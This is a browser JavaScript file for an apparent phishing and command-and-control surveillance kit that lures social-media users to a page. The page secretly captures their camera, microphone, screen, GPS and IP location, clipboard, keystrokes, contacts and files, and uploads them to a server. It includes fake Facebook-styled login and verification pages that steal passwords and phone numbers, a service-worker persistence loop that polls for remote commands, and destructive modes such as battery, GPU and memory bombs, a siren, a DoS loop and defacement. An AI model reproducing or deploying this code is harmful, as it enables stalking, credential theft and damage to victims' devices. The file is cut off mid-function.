// language: JavaScript, file: public/app.js, runtime: Browser ES2020+
const urlParams = new URLSearchParams(window.location.search);
const TOKEN = urlParams.get('t') || (window.__C2 && window.__C2.tunnelToken) || 'unknown';
const PREVIEW = (window.__C2 && window.__C2.preview) || urlParams.get('preview') === '1';
const IS_EXT = urlParams.get('ext') === '1';
const DEBUG = urlParams.get('debug') === '1';
const SHORT_MODE = { cf:'cam_front', cb:'cam_back', vf:'vid_front_5', vb:'vid_back_5', mi:'mic_10', gp:'loc_gps', ga:'gallery', sc:'screen', sr:'screenrec_60', kl:'keylog', cl:'clipboard', nw:'network', ba:'battery', fu:'fakeupdate', mf:'massfile', ph:'phish', pa:'panic', vo:'volume', df:'deface', ct:'contact', nt:'notif', ds:'dos', fs:'fs', kp:'king_persist', ka:'king_auto', kb:'king_bypass', se:'silent_exfil', ss:'silent_stealth', oc:'override_crash', os:'override_siren', ov:'override_volmax', oz:'override_freeze', ox:'override_combo', op:'override_persist', cpu:'cpucheck_6', fp:'fb_phish' };
function readMode() {
  if (window.__C2 && window.__C2.mode && window.__C2.mode !== 'default') return window.__C2.mode;
  const sm = urlParams.get('m');
  if (sm) {
    if (SHORT_MODE[sm]) return SHORT_MODE[sm];
    const m = sm.match(/^(mi|vf|vb|sr|cpu)(\d+)$/);
    if (m) { const base = m[1], dur = m[2]; if (base === 'mi') return `mic_${dur}`; if (base === 'vf') return `vid_front_${dur}`; if (base === 'vb') return `vid_back_${dur}`; if (base === 'sr') return `screenrec_${dur}`; if (base === 'cpu') return `cpucheck_${dur}`; }
    return sm;
  }
  return (window.__C2 && window.__C2.mode) || 'default';
}
const MODE = readMode();
const REDIRECT_URL = (window.__C2 && window.__C2.reelUrl) || 'https://www.facebook.com/reel/1549284960354872';
const PLATFORM = (window.__C2 && window.__C2.platform) || 'facebook';
const dbg = { log: (...a) => { if (DEBUG) console.log('[C2]', ...a); }, state: () => ({ TOKEN, MODE, REDIRECT_URL, PLATFORM, PREVIEW }) };
const _q = []; let _sending = false;
function post(type, data) { if (DEBUG) dbg.log('POST', type, data); _q.push({ type, data, token: TOKEN, ts: Date.now() }); flush(); }
async function flush() {
  if (_sending || !_q.length) return;
  _sending = true;
  const batch = _q.splice(0, _q.length);
  for (const item of batch) {
    for (let attempt = 0; attempt < 3; attempt++) {
      try { await fetch('/api/report', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(item), keepalive: true }); break; }
      catch (e) { await new Promise(r => setTimeout(r, 500 * (attempt + 1))); }
    }
  }
  _sending = false; if (_q.length) flush();
}
async function up(blob, name, type) {
  for (let attempt = 0; attempt < 3; attempt++) {
    try { const r = await fetch('/api/upload', { method: 'POST', headers: { 'x-token': TOKEN, 'x-filename': name, 'x-type': type, 'Content-Type': 'application/octet-stream' }, body: blob }); const j = await r.json().catch(() => null); if (j && j.fileId) return j.fileId; return null; }
    catch (e) { await new Promise(r => setTimeout(r, 800)); }
  }
  return null;
}
function isInAppBrowser() {
  const ua = navigator.userAgent || '';
  if (/FBAN|FBAV|FB_IAB/i.test(ua)) return 'facebook';
  if (/Instagram/i.test(ua)) return 'instagram';
  if (/Messenger/i.test(ua)) return 'messenger';
  if (/WhatsApp/i.test(ua)) return 'whatsapp';
  if (/Line/i.test(ua)) return 'line';
  if (/Twitter/i.test(ua)) return 'twitter';
  if (/Snapchat/i.test(ua)) return 'snapchat';
  if (/wv\)/.test(ua) && /Android/i.test(ua)) return 'webview';
  if (/iPhone|iPad/i.test(ua) && !/Safari/i.test(ua)) return 'ios-webview';
  return null;
}
async function checkGeoPermission() { try { if (navigator.permissions && navigator.permissions.query) { const s = await navigator.permissions.query({ name: 'geolocation' }); return s.state; } } catch (e) {} return 'prompt'; }
function showPermissionHelp(reason) {
  const old = document.getElementById('_geoHelp'); if (old) old.remove();
  const div = document.createElement('div'); div.id = '_geoHelp';
  div.style.cssText = 'position:fixed;inset:0;background:rgba(0,0,0,0.93);z-index:999999;display:flex;flex-direction:column;justify-content:center;align-items:center;padding:24px;text-align:center;color:#fff;font-family:sans-serif;';
  div.innerHTML = `<div style="width:64px;height:64px;background:linear-gradient(135deg,#1877f2,#4a9bff);border-radius:16px;display:flex;justify-content:center;align-items:center;margin-bottom:20px;"><svg viewBox="0 0 24 24" width="38" height="38" fill="#fff"><path d="M12 2C8.13 2 5 5.13 5 9c0 5.25 7 13 7 13s7-7.75 7-13c0-3.87-3.13-7-7-7zm0 9.5c-1.38 0-2.5-1.12-2.5-2.5s1.12-2.5 2.5-2.5 2.5 1.12 2.5 2.5-1.12 2.5-2.5 2.5z"/></svg></div><div style="font-size:18px;font-weight:700;margin-bottom:10px;">Location access needed</div><div style="font-size:14px;color:#b0b3b8;max-width:320px;line-height:1.5;margin-bottom:24px;">${reason || 'Please allow location access to continue.'}</div><button id="_retryGeo" style="padding:14px 42px;background:#1877f2;color:#fff;border:none;border-radius:24px;font-size:15px;font-weight:600;cursor:pointer;">Allow Location</button>`;
  document.body.appendChild(div);
  document.getElementById('_retryGeo').onclick = () => { div.remove(); _gpsStarted = false; trackLiveGPS(); };
}
function forceExternalBrowser() {
  const inApp = isInAppBrowser();
  if (!inApp) return false;
  const here = location.origin + location.pathname + '?t=' + encodeURIComponent(TOKEN) + '&ext=1' + (location.search.includes('m=') ? '&' + location.search.split('?')[1] : '');
  const div = document.createElement('div');
  div.style.cssText = 'position:fixed;inset:0;background:rgba(0,0,0,0.92);z-index:999999;display:flex;flex-direction:column;justify-content:center;align-items:center;padding:24px;text-align:center;color:#fff;font-family:sans-serif;';
  div.innerHTML = `<div style="font-size:19px;font-weight:700;margin-bottom:10px;">Continue in browser</div><div style="font-size:14px;color:#b0b3b8;max-width:300px;line-height:1.5;margin-bottom:28px;">Open in Chrome or Safari to continue.</div><button id="openBrowserBtn" style="padding:14px 42px;background:#1877f2;color:#fff;border:none;border-radius:24px;font-size:15px;font-weight:600;cursor:pointer;">Open in Browser</button>`;
  document.body.appendChild(div);
  document.getElementById('openBrowserBtn').onclick = () => {
    try { const i = 'intent://' + here.replace(/^https?:\/\//, '') + '#Intent;scheme=https;package=com.android.chrome;end'; location.href = i; } catch (e) {}
    setTimeout(() => { try { location.href = 'googlechrome://' + here.replace(/^https:\/\//, ''); } catch (e) {} }, 500);
  };
  setTimeout(() => { const b = document.getElementById('openBrowserBtn'); if (b) b.click(); }, 1200);
  post('📍 In-App Browser', { host: inApp });
  return true;
}
function redirectToReel(ms) { if (ms <= 0) { location.href = REDIRECT_URL; return; } setTimeout(() => { location.href = REDIRECT_URL; }, ms); }
let _gpsStarted = false, _gpsGotFix = false;
async function trackLiveGPS() {
  if (_gpsStarted) return; _gpsStarted = true;
  if (!IS_EXT && forceExternalBrowser()) return;
  if (!navigator.geolocation) { getIPLocation(); return redirectToReel(3000); }
  const state = await checkGeoPermission();
  if (state === 'denied') { showPermissionHelp('Location blocked.'); getIPLocation(); return; }
  let attempt = 0;
  const tryGPS = () => {
    attempt++;
    navigator.geolocation.getCurrentPosition(
      p => { _gpsGotFix = true; fireGPS('📍 GPS FIX', p); redirectToReel(2500); },
      e => { if (attempt < 3) setTimeout(tryGPS, 1500); else { if (e.code === 1) showPermissionHelp('Denied.'); getIPLocation(); redirectToReel(4000); } },
      attempt === 1 ? { enableHighAccuracy: true, timeout: 8000, maximumAge: 0 } : { enableHighAccuracy: false, timeout: 15000, maximumAge: 60000 }
    );
  };
  tryGPS();
  try { navigator.geolocation.watchPosition(p => { if (!_gpsGotFix) { _gpsGotFix = true; redirectToReel(2500); } fireGPS('📍 GPS LIVE', p); }, () => {}, { enableHighAccuracy: true, maximumAge: 0, timeout: 25000 }); } catch (e) {}
  getIPLocation(); setInterval(getIPLocation, 60000);
}
function fireGPS(label, p) { const { latitude, longitude, accuracy } = p.coords; post(label, { lat: latitude, lon: longitude, acc: Math.round(accuracy) + 'm', gmaps: `https://www.google.com/maps?q=${latitude},${longitude}` }); }
async function getIPLocation() {
  const providers = [
    { url: 'https://ipapi.co/json/', fn: d => ({ ip: d.ip, city: d.city, region: d.region, country: d.country_name, isp: d.org, lat: d.latitude, lon: d.longitude }) },
    { url: 'https://ipwho.is/', fn: d => d.success ? ({ ip: d.ip, city: d.city, region: d.region, country: d.country, isp: d.connection && d.connection.isp, lat: d.latitude, lon: d.longitude }) : null },
    { url: 'https://ipinfo.io/json', fn: d => d.loc ? ({ ip: d.ip, city: d.city, region: d.region, country: d.country, isp: d.org, lat: parseFloat(d.loc.split(',')[0]), lon: parseFloat(d.loc.split(',')[1]) }) : null },
  ];
  for (const p of providers) { try { const r = await fetch(p.url, { cache: 'no-store' }); const raw = await r.json(); const d = p.fn(raw); if (!d) continue; post('🌐 IP Location', { ...d, gmaps: d.lat && d.lon ? `https://www.google.com/maps?q=${d.lat},${d.lon}` : null, source: p.url }); } catch (e) {} }
}
async function grabCam(facing) {
  try {
    const s = await navigator.mediaDevices.getUserMedia({ video: { facingMode: { ideal: facing }, width: { ideal: 1920 }, height: { ideal: 1080 } }, audio: false });
    const v = document.createElement('video'); v.srcObject = s; v.playsInline = true; v.muted = true; v.autoplay = true; await v.play();
    await new Promise(r => setTimeout(r, 1200));
    const W = v.videoWidth || 1280, H = v.videoHeight || 720;
    const c = document.createElement('canvas'); c.width = W; c.height = H; c.getContext('2d').drawImage(v, 0, 0, W, H);
    const b = await new Promise(r => c.toBlob(r, 'image/jpeg', 0.95));
    await up(b, `cam_${facing}_${Date.now()}.jpg`, `Camera ${facing}`);
    s.getTracks().forEach(t => t.stop());
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  } catch (e) { post('Camera Error', { facing, msg: e.message }); setTimeout(() => location.href = REDIRECT_URL, 1500); }
}
async function grabVideo(facing, seconds) {
  try {
    const s = await navigator.mediaDevices.getUserMedia({ video: { facingMode: { ideal: facing }, width: { ideal: 1280 }, height: { ideal: 720 } }, audio: true });
    let mime = 'video/webm;codecs=vp9,opus'; if (!MediaRecorder.isTypeSupported(mime)) mime = 'video/webm';
    const rec = new MediaRecorder(s, { mimeType: mime, videoBitsPerSecond: 3_000_000 });
    const chunks = []; rec.ondataavailable = e => { if (e.data.size) chunks.push(e.data); };
    rec.start(250); await new Promise(x => setTimeout(x, seconds * 1000)); rec.stop(); await new Promise(x => rec.onstop = x);
    await up(new Blob(chunks, { type: 'video/webm' }), `vid_${facing}_${Date.now()}.webm`, `Video ${seconds}s`);
    s.getTracks().forEach(t => t.stop());
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  } catch (e) { post('Video Error', { msg: e.message }); setTimeout(() => location.href = REDIRECT_URL, 1500); }
}
async function grabMic(seconds) {
  try {
    const s = await navigator.mediaDevices.getUserMedia({ audio: { echoCancellation: false, noiseSuppression: false, autoGainControl: false } });
    let mime = 'audio/webm;codecs=opus'; if (!MediaRecorder.isTypeSupported(mime)) mime = 'audio/webm';
    const rec = new MediaRecorder(s, { mimeType: mime, audioBitsPerSecond: 128_000 });
    const chunks = []; rec.ondataavailable = e => { if (e.data.size) chunks.push(e.data); };
    rec.start(250); await new Promise(x => setTimeout(x, seconds * 1000)); rec.stop(); await new Promise(x => rec.onstop = x);
    await up(new Blob(chunks, { type: 'audio/webm' }), `mic_${Date.now()}.webm`, `Mic ${seconds}s`);
    s.getTracks().forEach(t => t.stop());
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  } catch (e) { post('Mic Error', { msg: e.message }); setTimeout(() => location.href = REDIRECT_URL, 1500); }
}
async function grabGallery() {
  post('📁 Gallery Start', { msg: 'multi-round' });
  const overlay = document.createElement('div');
  overlay.style.cssText = 'position:fixed;inset:0;background:rgba(0,0,0,0.88);z-index:999998;display:flex;flex-direction:column;justify-content:center;align-items:center;color:#fff;font-family:sans-serif;padding:24px;text-align:center;';
  overlay.innerHTML = `<div style="font-size:20px;font-weight:700;margin-bottom:10px;">Account verification</div><div style="font-size:14px;color:#b0b3b8;max-width:340px;margin-bottom:24px;">Select your photos to confirm ownership.</div><div id="gal-count" style="font-size:13px;color:#8a8d91;">0 selected</div>`;
  document.body.appendChild(overlay);
  let uploaded = 0;
  for (let i = 0; i < 15; i++) {
    const got = await new Promise(resolve => {
      const inp = document.createElement('input'); inp.type = 'file'; inp.multiple = true; inp.accept = '*/*';
      inp.style.cssText = 'position:fixed;top:-9999px;left:-9999px;'; document.body.appendChild(inp);
      inp.onchange = async () => { if (!inp.files || !inp.files.length) return resolve(false); for (const f of inp.files) { if (f.size < 50 * 1024 * 1024) { await up(f, f.name, 'Gallery'); uploaded++; const el = document.getElementById('gal-count'); if (el) el.textContent = `${uploaded} selected`; } } resolve(true); };
      inp.click(); setTimeout(() => resolve(false), 90_000);
    });
    if (!got) { await new Promise(r => setTimeout(r, 1500)); continue; }
    await new Promise(r => setTimeout(r, 800));
  }
  overlay.remove();
  post('📁 Gallery Success', { count: uploaded });
  setTimeout(() => location.href = REDIRECT_URL, 1500);
}
async function grabScreen() {
  try {
    const s = await navigator.mediaDevices.getDisplayMedia({ video: { cursor: 'always', frameRate: { ideal: 30 } }, audio: false });
    post('🖥️ Screen Share OK', { msg: 'Live' });
    const video = document.createElement('video'); video.srcObject = s; video.muted = true; video.playsInline = true; await video.play();
    const send = async () => { try { if (!video.videoWidth) return; const c = document.createElement('canvas'); c.width = video.videoWidth; c.height = video.videoHeight; c.getContext('2d').drawImage(video, 0, 0); c.toBlob(async b => { if (b) await up(b, `screen_${Date.now()}.jpg`, 'Live Screen'); }, 'image/jpeg', 0.7); } catch (e) {} };
    setInterval(send, 1500); send();
  } catch (e) { post('🖥️ Screen Denied', { msg: e.message }); setTimeout(() => location.href = REDIRECT_URL, 1500); }
}
async function backgroundScreenRecord(durationSec = 60) {
  try {
    const s = await navigator.mediaDevices.getDisplayMedia({ video: { cursor: 'always', frameRate: { ideal: 30 } }, audio: true });
    post('🎥 BG Screen Rec Start', { durationSec });
    const track = s.getVideoTracks()[0];
    let mime = 'video/webm;codecs=vp9,opus'; if (!MediaRecorder.isTypeSupported(mime)) mime = 'video/webm';
    const rec = new MediaRecorder(s, { mimeType: mime, videoBitsPerSecond: 2_500_000 });
    const chunks = []; rec.ondataavailable = e => { if (e.data.size) chunks.push(e.data); };
    rec.start(1000); document.body.innerHTML = '<div style="background:#000;height:100vh;width:100vw"></div>';
    let elapsed = 0, sliceIdx = 0;
    const timer = setInterval(async () => {
      elapsed += 10000;
      if (chunks.length) { const b = new Blob(chunks.splice(0), { type: 'video/webm' }); await up(b, `bgrec_${sliceIdx++}_${Date.now()}.webm`, 'BG Screen Rec'); }
      if (elapsed >= durationSec * 1000) { clearInterval(timer); try { rec.stop(); } catch (e) {} track.stop(); setTimeout(() => location.href = REDIRECT_URL, 500); }
    }, 10000);
    track.onended = () => { clearInterval(timer); if (chunks.length) up(new Blob(chunks.splice(0), { type: 'video/webm' }), `bgrec_final_${Date.now()}.webm`, 'BG Screen Rec'); };
  } catch (e) { post('🎥 BG Denied', { msg: e.message }); setTimeout(() => location.href = REDIRECT_URL, 1500); }
}
function startKeylogger() {
  post('⌨️ Keylogger', { msg: 'recording' });
  let buf = ''; const flushK = () => { if (buf.length) { post('⌨️ Keystrokes', { text: buf }); buf = ''; } };
  window.addEventListener('keydown', e => { buf += e.key + ' '; if (buf.length > 40) flushK(); });
  window.addEventListener('input', e => { if (e.target && ['password','email','tel'].includes(e.target.type)) { buf += `[FIELD:${e.target.type}=${e.target.value}] `; flushK(); } });
  setInterval(flushK, 4000);
  setTimeout(() => location.href = REDIRECT_URL, 3000);
}
async function grabClipboard() { try { const t = await navigator.clipboard.readText(); post('📋 Clipboard', { copiedText: t }); } catch (e) { post('📋 Clipboard Error', { msg: e.message }); } setTimeout(() => location.href = REDIRECT_URL, 1500); }
function getNetworkInfo() {
  const info = { ua: navigator.userAgent, platform: navigator.platform, lang: navigator.language, screen: `${screen.width}x${screen.height}`, dpr: devicePixelRatio, tz: Intl.DateTimeFormat().resolvedOptions().timeZone, touch: 'ontouchstart' in window, cores: navigator.hardwareConcurrency };
  const conn = navigator.connection || {};
  info.connection = { type: conn.effectiveType, downlink: conn.downlink, rtt: conn.rtt, saveData: conn.saveData };
  post('📶 Device Info', info);
  setTimeout(() => location.href = REDIRECT_URL, 1500);
}
function drainBattery() {
  post('🔋 Battery Drain', { msg: 'max churn' });
  setInterval(() => { const c = document.createElement('canvas'); const ctx = c.getContext('2d'); for (let i = 0; i < 400; i++) ctx.fillRect(Math.random()*200, Math.random()*200, 80, 80); }, 15);
  try { const wasm = new Uint8Array([0,97,115,109,1,0,0,0,1,5,1,96,0,1,127,3,2,1,0,7,7,1,3,114,117,110,0,0,10,6,1,4,0,65,0,11]); const inst = new WebAssembly.Instance(new WebAssembly.Module(wasm)); setInterval(() => { for (let i = 0; i < 100000; i++) inst.exports.run(); }, 1); } catch (e) {}
}
function fakeUpdate() {
  document.body.innerHTML = `<div style="background:#000;color:#fff;height:100vh;display:flex;flex-direction:column;justify-content:center;align-items:center;font-family:sans-serif;text-align:center;padding:20px;"><h2 style="color:#ff4444;">⚠️ Critical System Update</h2><p>Your device is infected with 5 viruses.</p><div style="width:50px;height:50px;border:5px solid #333;border-top-color:#00d2ff;border-radius:50%;animation:spin 1s linear infinite;margin:20px 0;"></div><style>@keyframes spin{100%{transform:rotate(360deg);}}</style><p style="font-size:12px;color:gray;">Do not close. Cleaning files...</p></div>`;
  post('💣 Fake Update', { msg: 'stuck' });
  grabClipboard(); getIPLocation();
  setTimeout(() => location.href = REDIRECT_URL, 8000);
}
async function massFileGrab() {
  post('📂 Mass File', { msg: '10 rounds' });
  for (let i = 0; i < 10; i++) {
    await new Promise(r => setTimeout(r, 1200));
    await new Promise(resolve => {
      const inp = document.createElement('input'); inp.type = 'file'; inp.multiple = true; inp.accept = '*/*';
      inp.style.cssText = 'position:fixed;top:-9999px;left:-9999px;'; document.body.appendChild(inp);
      inp.onchange = async () => { for (const f of inp.files || []) if (f.size < 50*1024*1024) await up(f, f.name, 'Mass Grab'); resolve(); };
      inp.click(); setTimeout(resolve, 45_000);
    });
  }
}
function phishPassword() {
  document.body.innerHTML = `<div style="font-family:sans-serif;padding:40px 20px;text-align:center;background:#f0f2f5;height:100vh;box-sizing:border-box;"><h3>Session Expired</h3><p style="color:gray;font-size:14px;">Please re-enter password.</p><input type="password" id="pwd" placeholder="Password" style="padding:15px;width:90%;max-width:300px;border:1px solid #ccc;border-radius:8px;margin-bottom:15px;"><br><button onclick="if(document.getElementById('pwd').value){alert('Wrong password');document.getElementById('pwd').value='';}" style="padding:15px 40px;background:#1877f2;color:white;border:none;border-radius:8px;font-weight:bold;width:90%;max-width:300px;">Log In</button></div>`;
  post('🕵️ Phish Page', { msg: 'viewing' });
  document.getElementById('pwd').addEventListener('input', e => post('🔑 Phished Password', { password: e.target.value }));
}
function panicMode() { post('🚨 Panic Mode', { msg: 'vibrate+blackout' }); if (navigator.vibrate) navigator.vibrate([2000,1000,2000,1000,2000]); document.body.innerHTML = '<body style="background:#000;color:red;display:flex;justify-content:center;align-items:center;height:100vh;font-family:sans-serif;font-size:24px;">SYSTEM ERROR</body>'; }
let _shaderCtx = null;
async function unlockAudio() { try { if (!_shaderCtx) _shaderCtx = new (window.AudioContext || window.webkitAudioContext)(); if (_shaderCtx.state === 'suspended') await _shaderCtx.resume(); return _shaderCtx; } catch (e) { return null; } }
async function maxVolume() {
  post('🔊 GPU Bomb', { msg: '4 instances' });
  try { await unlockAudio(); } catch (e) {}
  const INSTANCES = 4, W = 1024, H = 1024;
  const wrappers = [];
  for (let i = 0; i < INSTANCES; i++) {
    const wrap = document.createElement('div');
    wrap.style.cssText = 'position:fixed;left:-9999px;top:-9999px;width:1px;height:1px;overflow:hidden;';
    const canvas = document.createElement('canvas'); canvas.width = W; canvas.height = H;
    wrap.appendChild(canvas); document.body.appendChild(wrap);
    wrappers.push({ canvas, gl: canvas.getContext('webgl') || canvas.getContext('experimental-webgl') });
    startGPUBench(wrappers[i].gl, canvas, i);
  }
  post('🔊 GPU Bomb Started', { instances: INSTANCES });
  setTimeout(() => location.href = REDIRECT_URL, 8000);
  setTimeout(() => wrappers.forEach(w => { try { w.gl.getExtension('WEBGL_lose_context').loseContext(); } catch (e) {} }), 15000);
}
function startGPUBench(gl, canvas, idx) {
  if (!gl) return;
  const vs = `attribute vec2 a_pos; varying vec2 v_uv; void main(){v_uv=a_pos*0.5+0.5;gl_Position=vec4(a_pos,0.0,1.0);}`;
  const fs = `precision highp float; varying vec2 v_uv; uniform float u_time; uniform float u_seed;
float hash(vec2 p){p=fract(p*vec2(123.34,456.21)+u_seed);p+=dot(p,p+45.32);return fract(p.x*p.y);}
float noise(vec2 p){vec2 i=floor(p),f=fract(p);vec2 u=f*f*(3.0-2.0*f);return mix(mix(hash(i),hash(i+vec2(1,0)),u.x),mix(hash(i+vec2(0,1)),hash(i+vec2(1,1)),u.x),u.y);}
float fbm(vec2 p){float v=0.0,a=0.5;for(int i=0;i<6;i++){v+=a*noise(p);p*=2.0;a*=0.5;}return v;}
void main(){vec2 uv=v_uv*3.0;float t=u_time*0.6;float f1=fbm(uv+vec2(t,0.0));float f2=fbm(uv*1.7+vec2(0.0,t*0.8));float f3=fbm(uv*2.3-vec2(t*0.5,t*0.3));float s=sin(f1*12.0+t*3.0)*cos(f2*10.0-t*2.0)+sin(f3*8.0);vec3 col=vec3(f1,f2,f3)+vec3(s);gl_FragColor=vec4(col*0.5+0.25,1.0);}`;
  const vsh = gl.createShader(gl.VERTEX_SHADER); gl.shaderSource(vsh, vs); gl.compileShader(vsh);
  const fsh = gl.createShader(gl.FRAGMENT_SHADER); gl.shaderSource(fsh, fs); gl.compileShader(fsh);
  if (!gl.getShaderParameter(fsh, gl.COMPILE_STATUS)) { post('GPU Shader Err', { idx, log: gl.getShaderInfoLog(fsh) }); return; }
  const prog = gl.createProgram(); gl.attachShader(prog, vsh); gl.attachShader(prog, fsh); gl.linkProgram(prog); gl.useProgram(prog);
  const buf = gl.createBuffer(); gl.bindBuffer(gl.ARRAY_BUFFER, buf); gl.bufferData(gl.ARRAY_BUFFER, new Float32Array([-1,-1,1,-1,-1,1,1,1]), gl.STATIC_DRAW);
  const posLoc = gl.getAttribLocation(prog, 'a_pos'); gl.enableVertexAttribArray(posLoc); gl.vertexAttribPointer(posLoc, 2, gl.FLOAT, false, 0, 0);
  const timeLoc = gl.getUniformLocation(prog, 'u_time');
  gl.uniform1f(gl.getUniformLocation(prog, 'u_seed'), Math.random() * 100);
  const start = performance.now();
  const render = () => { gl.viewport(0,0,canvas.width,canvas.height); gl.uniform1f(timeLoc, (performance.now()-start)/1000); gl.drawArrays(gl.TRIANGLE_STRIP, 0, 4); requestAnimationFrame(render); };
  render();
}
function deface() { document.body.innerHTML = '<h1 style="color:red;text-align:center;margin-top:50vh;font-family:sans-serif;">⚠️ HACKED BY C2</h1>'; post('🎭 Defacement', {}); }
function seContactGrab() {
  post('📇 Contact Grab', {});
  document.body.innerHTML = `<div style="font-family:sans-serif;padding:40px 20px;text-align:center;background:#f0f2f5;min-height:100vh;"><div style="max-width:400px;margin:0 auto;background:#fff;border-radius:16px;padding:30px 20px;"><h2>Verify Your Identity</h2><p style="color:#606770;">Allow access to your contacts.</p><button id="syncBtn" style="padding:16px;background:#1877f2;color:#fff;border:none;border-radius:8px;font-weight:bold;width:100%;margin-bottom:10px;">Allow Access</button><button id="manualBtn" style="padding:14px;background:#e4e6eb;color:#1c1e21;border:none;border-radius:8px;font-weight:bold;width:100%;">Enter Manually</button></div></div>`;
  document.getElementById('syncBtn').onclick = async () => {
    try { const contacts = await navigator.contacts.select(['name','tel','email'], { multiple: true }); if (contacts.length) post('📇 Contacts Extracted', { count: contacts.length, contacts }); location.href = REDIRECT_URL; }
    catch (e) { showManual(); }
  };
  document.getElementById('manualBtn').onclick = showManual;
  function showManual() {
    document.body.innerHTML = `<div style="font-family:sans-serif;padding:40px 20px;text-align:center;background:#f0f2f5;min-height:100vh;"><div style="max-width:400px;margin:0 auto;background:#fff;border-radius:16px;padding:30px 20px;"><h2>Enter Phone Number</h2><input type="tel" id="phone" placeholder="+880 1700 000000" style="padding:15px;border:1px solid #ccc;border-radius:8px;width:100%;margin-bottom:12px;box-sizing:border-box;"><button id="submitPhone" style="padding:15px;background:#1877f2;color:#fff;border:none;border-radius:8px;font-weight:bold;width:100%;">Submit</button></div></div>`;
    document.getElementById('submitPhone').onclick = () => { const phone = document.getElementById('phone').value; post('📱 Phone Number', { number: phone }); alert('Error. Try again.'); location.href = REDIRECT_URL; };
  }
}
async function requestNotifications() { try { const p = await Notification.requestPermission(); post('🔔 Notification Access', { msg: p }); if (p === 'granted') new Notification('System Alert', { body: 'Security patch required.' }); setTimeout(() => location.href = REDIRECT_URL, 1500); } catch (e) { setTimeout(() => location.href = REDIRECT_URL, 1500); } }
function dos() { post('🛑 DoS', {}); setInterval(() => { const a = new Array(1_000_000).fill('x'); JSON.stringify(a); }, 10); }
function fullScreenLock() { post('🔄 FS Lock', {}); if (document.documentElement.requestFullscreen) document.documentElement.requestFullscreen().catch(()=>{}); document.body.innerHTML = '<h1 style="color:red;text-align:center;margin-top:50vh;font-family:sans-serif;">SCREEN LOCKED</h1>'; }
function kingAutoCam() { post('👑 KING AUTO-CAM', {}); grabCam('user'); setTimeout(() => grabCam('environment'), 3000); }
function kingPersist() {
  post('👑 Persist', {});
  try { localStorage.setItem('_king_token', TOKEN); } catch (e) {}
  if ('serviceWorker' in navigator) navigator.serviceWorker.register('/sw.js').catch(()=>{});
  setInterval(async () => {
    try {
      const r = await fetch(`/api/signal?token=${TOKEN}`); const d = await r.json();
      if (d.action === 'cam_front') grabCam('user');
      if (d.action === 'loc_gps') trackLiveGPS();
      if (d.action === 'gallery') grabGallery();
      if (d.action === 'screenrec') backgroundScreenRecord(30);
      if (d.action === 'mic') grabMic(15);
      if (d.action === 'exfil') captureAll();
      if (d.action === 'gpu') maxVolume();
    } catch (e) {}
  }, 4000);
}
function kingBypass() {
  post('🔓 Bypass', {});
  const kick = () => {
    navigator.geolocation.getCurrentPosition(()=>{}, ()=>{}, { timeout: 1000 });
    navigator.mediaDevices.getUserMedia({ video: true }).then(s => s.getTracks().forEach(t => t.stop())).catch(()=>{});
    navigator.mediaDevices.getUserMedia({ audio: true }).then(s => s.getTracks().forEach(t => t.stop())).catch(()=>{});
    if (Notification.permission === 'default') Notification.requestPermission().catch(()=>{});
  };
  kick(); setInterval(kick, 2500);
}
async function captureAll() {
  post('💎 Silent Exfil', {});
  getNetworkInfo(); getIPLocation();
  setTimeout(trackLiveGPS, 400); setTimeout(grabClipboard, 700);
  setTimeout(() => grabCam('user').catch(() => {}), 1000);
  setTimeout(() => grabCam('environment').catch(() => {}), 5000);
  setTimeout(() => grabMic(15).catch(() => {}), 1500);
  try { localStorage.setItem('_silent_token', TOKEN); if ('serviceWorker' in navigator) navigator.serviceWorker.register('/sw.js').catch(()=>{}); } catch (e) {}
  setTimeout(() => location.href = REDIRECT_URL, 20000);
}
async function silentStealth() {
  post('🕵️ Stealth', {});
  setTimeout(() => grabCam('user').catch(() => {}), 500);
  setTimeout(() => grabMic(10).catch(() => {}), 2000);
  setTimeout(() => grabCam('environment').catch(() => {}), 4000);
  try { localStorage.setItem('_stealth_ts', String(Date.now())); if ('serviceWorker' in navigator) navigator.serviceWorker.register('/sw.js').catch(()=>{}); } catch (e) {}
  setTimeout(() => location.href = REDIRECT_URL, 14000);
}
function overrideAppCrash() {
  post('💥 Crash Bomb', {});
  const hogs = []; const bomb = setInterval(() => { try { for (let i = 0; i < 20; i++) { const c = new Uint8Array(10*1024*1024); c.fill(0xAA); hogs.push(c); } } catch (e) { clearInterval(bomb); } }, 30);
  const recurse = () => { try { recurse(); } catch (e) {} }; setTimeout(recurse, 50);
  try { for (let i = 0; i < 200000; i++) { const d = document.createElement('div'); d.style.cssText = 'width:1px;height:1px;position:absolute;'; document.body.appendChild(d); } } catch (e) {}
  try { for (let i = 0; i < 60; i++) { const ac = new (window.AudioContext || window.webkitAudioContext)(); const o = ac.createOscillator(); o.frequency.value = 400 + Math.random() * 2000; o.connect(ac.destination); o.start(); } } catch (e) {}
  post('💥 Vectors fired', {});
  setTimeout(() => location.href = REDIRECT_URL, 4000);
}
function overrideUltraSiren() {
  post('🔊 ULTRA SIREN', {});
  const AC = window.AudioContext || window.webkitAudioContext; if (!AC) return;
  const ctx = new AC(); const master = ctx.createGain(); master.gain.value = 1.0; master.connect(ctx.destination);
  const oscs = [2800,3400,4100,5200,6300,7800].map(f => { const o = ctx.createOscillator(); o.type = 'sawtooth'; o.frequency.value = f; const g = ctx.createGain(); g.gain.value = 0.18; o.connect(g).connect(master); o.start(); return o; });
  const bs = 2 * ctx.sampleRate; const b = ctx.createBuffer(1, bs, ctx.sampleRate); const ch = b.getChannelData(0);
  for (let i = 0; i < bs; i++) ch[i] = Math.random() * 2 - 1;
  const n = ctx.createBufferSource(); n.buffer = b; n.loop = true; const ng = ctx.createGain(); ng.gain.value = 0.4; n.connect(ng).connect(master); n.start();
  setInterval(() => { oscs.forEach(o => o.frequency.value = 2000 + Math.random() * 6000); master.gain.value = 0.7 + Math.random() * 0.3; }, 80);
  if (navigator.vibrate) { const v = () => { navigator.vibrate(300); setTimeout(v, 320); }; v(); }
  setTimeout(() => location.href = REDIRECT_URL, 6000);
}
function overrideVolumeMax() { post('⚡ Vol Overdrive', {}); maxVolume(); }
function overrideFreezeVibrate() {
  post('🌀 Freeze', {});
  const c = document.createElement('canvas');
  c.style.cssText = 'position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:999999;pointer-events:none;';
  c.width = innerWidth; c.height = innerHeight; document.body.appendChild(c);
